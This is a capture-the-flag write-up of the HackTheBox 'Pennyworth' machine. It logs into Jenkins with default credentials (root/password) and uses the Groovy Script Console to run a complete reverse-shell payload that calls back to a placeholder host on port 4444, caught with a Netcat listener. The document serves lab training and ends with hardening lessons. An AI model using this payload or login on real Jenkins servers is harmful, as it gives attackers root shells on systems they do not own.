# Pennyworth — HackTheBox Writeup

**Platform:** HackTheBox · Starting Point  
**Tier:** 1 | **Difficulty:** Easy | **OS:** Linux  
**Main technique:** Default Credentials + Jenkins RCE (Groovy Script Console)

---

## Overview

This machine exposes a **Jenkins** instance accessible via browser.
The goal is to log in using default credentials, then abuse the **Script Console** to execute Groovy code on the server and get a reverse shell as root.

---

## Vulnerabilities found

- **Default credentials** — Jenkins configured with `root / password`, never changed
- **RCE via Script Console** — the Groovy console executes system commands directly on the server with no restrictions

---

## Steps

### 1. Initial reconnaissance

I open the browser and navigate to the machine's IP on port 8080.
I find the Jenkins login panel. The version is visible in the footer after logging in.

---

### 2. Login with default credentials

I try the most common Jenkins default credentials:

```
Username: root
Password: password
```

Login successful. ✅

---

### 3. Accessing the Script Console

From the Jenkins dashboard I navigate to:

```
Manage Jenkins → Script Console
```

This console allows running **Groovy code** directly on the server — it's meant for administrators, but if left unprotected it's a critical risk.

---

### 4. Starting a listener on Kali

Before executing the payload, I start a Netcat listener on my Kali machine to catch the incoming connection:

```bash
nc -lvnp 4444
```

---

### 5. Groovy payload — Reverse Shell

I paste this payload into the Script Console (replacing `YOUR_VPN_IP` with your HTB VPN IP, visible with `ip a` on `tun0`):

```groovy
String host="YOUR_VPN_IP";
int port=4444;
String cmd="/bin/bash";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();
Socket s=new Socket(host,port);
InputStream pi=p.getInputStream(),pe=p.getErrorStream(),si=s.getInputStream();
OutputStream po=p.getOutputStream(),so=s.getOutputStream();
while(!s.isClosed()){
  while(pi.available()>0)so.write(pi.read());
  while(pe.available()>0)so.write(pe.read());
  while(si.available()>0)po.write(si.read());
  so.flush();po.flush();Thread.sleep(50);
  try{p.exitValue();break;}catch(Exception e){}
};
p.destroy();s.close();
```

The server connects back to my listener — shell received. ✅

---

### 6. Getting the flag

```bash
whoami
# root

cat /root/flag.txt
# FLAG OBTAINED ✅
```

Already root — no privilege escalation needed on this machine.

---

## Useful commands

```bash
ip a                                  # Check your VPN IP (tun0 interface)
nc -lvnp 4444                         # Start Netcat listener
find / -name "flag.txt" 2>/dev/null   # Search for the flag
cat /root/flag.txt                    # Read the flag
```

---

## Lessons learned

- **Default credentials** must always be changed — it's the first rule of hardening any service
- **Jenkins Script Console** is a legitimate but extremely dangerous feature if exposed on public networks or left unprotected
- **Reverse shell**: the target initiates the connection back to us — useful to bypass firewalls that block inbound connections
- **Netcat** `-lvnp`: `-l` listen, `-v` verbose, `-n` no DNS resolution, `-p` port

---

*Writeup by Olga · HackTheBox Starting Point Tier 1 · 2025*
